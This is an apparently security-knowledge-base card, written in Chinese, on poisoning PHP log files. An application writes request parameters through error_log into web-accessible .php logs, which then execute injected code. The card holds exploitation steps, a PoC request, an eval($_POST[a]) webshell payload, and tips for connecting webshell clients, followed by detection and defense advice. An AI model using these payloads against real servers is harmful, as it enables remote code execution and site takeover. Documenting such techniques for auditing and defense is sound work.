---
id: web-php-rce-error-log-request-param-webroot-php-log-webshell
title: 应用把请求参数 error_log 写入 Web 目录下 .php 日志：参数中注入 PHP 代码后直接访问日志 getshell
type: scenario
domain: web
path: web/php/rce
technique: error-log-request-param-webroot-php-log-webshell
tags:
- php
- error-log
- log-poisoning
- webshell
- code-execution
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V903
  verified_at: '2026-11-17T12:29:55+08:00'
  notes: 已对照原文+图04/05核对：BaseController.__construct 遍历 $_REQUEST 拼 url/addlog、addlog 用 error_log(...,3,'./log/'.日期.'-'.name.'.php') 写 web 目录 .php 日志与原文代码逐行一致；图04 日志内 url 与 search 字段出现 <?php eval($_POST[a]); ?>、<?php phpinfo(); ?>，图05 访问 /log/2021-06-10-api-a.php 返回 PHP Version 5.6.9，getshell 已实证。dedup_review 复核成立：既有 web-php-file-inclusion-php-error-log-poisoning-webshell 需可写 .user.ini/.htaccess 改 error_log 路径并经 Warning 携带 payload，本卡为应用自身把请求数据写入 .php 日志、无需写配置/无需 LFI，触发条件与 PoC 不同，--force 合理；access-log poisoning/user-ini 等候选均非同链。原文未标受影响版本，不设。PoC 未在本机复跑。
url: /docs/web/php/rce/web-php-rce-error-log-request-param-webroot-php-log-webshell/
draft: false
kb_aliases:
- error_log 写马
- 日志文件 getshell
- BaseController addlog 日志投毒
- 请求参数写日志 getshell
- .php 日志 webshell
---

## 一句话结论

应用控制器基类把 `$_REQUEST`（URL 与参数）通过 `error_log(..., 3, "./log/<日期>-<模块>.php")` 写入 Web 目录下以 `.php` 结尾的日志文件；攻击者在任意到达该控制器的请求参数或 URL 中放入 `<?php ... ?>`，payload 随日志落盘，直接访问该 `.php` 日志文件即被 PHP 解析执行（如 `?search=<?php phpinfo(); ?>`）。

## 原理

- 代码：`BaseController.__construct()` 遍历 `$_REQUEST` 拼出 `$canshu`，调用 `addlog(['url'=>'http://'.$_SERVER['HTTP_HOST'].$_SERVER['PHP_SELF'].'?'.$canshu], 'api-'.ACTION_NAME, '接口地址：')`，`addlog` 用 `error_log($description.':'.var_export($arr,true), 3, "./log/".date('Y-m-d')."-".$name.".php")` 追加写文件。
- `error_log` 的 message_type=3 表示写入指定文件，路径 `./log/<日期>-api-<ACTION_NAME>.php` 相对 Web 根，文件后缀为 `.php` 且位于 Web 可访问目录 —— 日志本身就是可执行脚本。
- 请求参数/URL 被 `var_export` 原样写入日志，不做 HTML/PHP 编码；攻击者在 `search`、`url` 等任意被记录字段放入 `<?php eval($_POST[a]); ?>`，代码片段即进入日志文件。
- 访问日志文件时，PHP 把 `<?php ?>` 之外的文本当 HTML 输出、块内代码执行，因此日志内容无需是合法 HTML 也能 getshell。
- 触发请求示例把 payload 同时放进 URL 与参数：`/index.php/Api/<a>Base/a?search=<?php eval($_POST[a]); ?>`；日志中 `url` 与 `接收参数` 两处都会出现 payload。

## 触发条件

- 目标应用在控制器基类/中间件中把请求数据写入 Web 目录下 `.php` 结尾的日志文件（如 THINKPHP 风格的 `./log/日期-模块.php`）。
- 日志目录可通过 Web 访问，且日志文件未被禁止解析。
- 能向任一触发日志记录的路由/参数发送请求（通常是公开接口）。
- Web 进程对日志目录有写权限（应用本身写日志即满足）。

## 利用步骤

1. 审计或探测日志路径与命名规律（如 `/log/2021-06-10-api-<ACTION>.php`），确认日志可直接访问且为 `.php`。
2. 构造请求，在 URL 或参数中写入 PHP payload，例如 `?search=<?php eval($_POST[a]); ?>`；路径可用 `/index.php/Api/<a>Base/a` 之类确保进入目标控制器。
3. 请求后访问生成的日志文件 `/log/<日期>-api-<ACTION>.php`。
4. 若页面返回并执行 PHP（如 phpinfo、一句话），用冰蝎/蚁剑等连接 `eval($_POST[a])` 或继续写 webshell。
5. 若 action 名不同，按日志命名规律枚举/推断对应文件名。

## PoC

```http
GET /index.php/Api/%3Ca%3EBase/a?search=%3C%3Fphp%20phpinfo()%3B%20%3F%3E HTTP/1.1
Host: target
```

日志文件内容示例（`log/2021-06-10-api-a.php`）：

```text
接口地址：:2021-06-10 23:15:17----array (
  'url' => 'http://target/index.php/Api/<a>Base/a?search=<?php phpinfo(); ?>',
)
接收参数：:2021-06-10 23:15:17----array (
  'search' => '<?php phpinfo(); ?>',
)
```

随后 `GET /log/2021-06-10-api-a.php` 返回 PHP Version 页面，原文本地测试成功 getshell；PoC 未在本机复跑。

## 变体与关联

- 关联：[[web-php-file-inclusion-php-error-log-poisoning-webshell]]（通过 .user.ini/.htaccess 控制 error_log 路径写马）、[[web-php-file-inclusion-access-log-poisoning-webshell]]（LFI 包含访问日志）。
- 变体：日志文件名/后缀可控（`.php`、`.php3`、`.phtml`）、日志包含 User-Agent/Referer/URL；若日志不可直接访问，可结合 LFI 包含或文件读取。
- 边界：日志目录在 Web 根外、日志后缀非可解析脚本、日志内容被编码转义时失效；`error_log` 路径不可写时失败。

## 检测与防御

- 检测：请求参数/URL 中出现 `<?php` 等标签；Web 目录下出现形如 `日期-api-*.php` 的日志文件且内容含请求数据；访问日志文件的请求。
- 防御：日志文件不要以可解析脚本后缀命名、存放于 Web 根外；对写入日志的请求数据做编码/过滤；禁止日志目录 Web 访问；代码审计移除危险日志拼接。
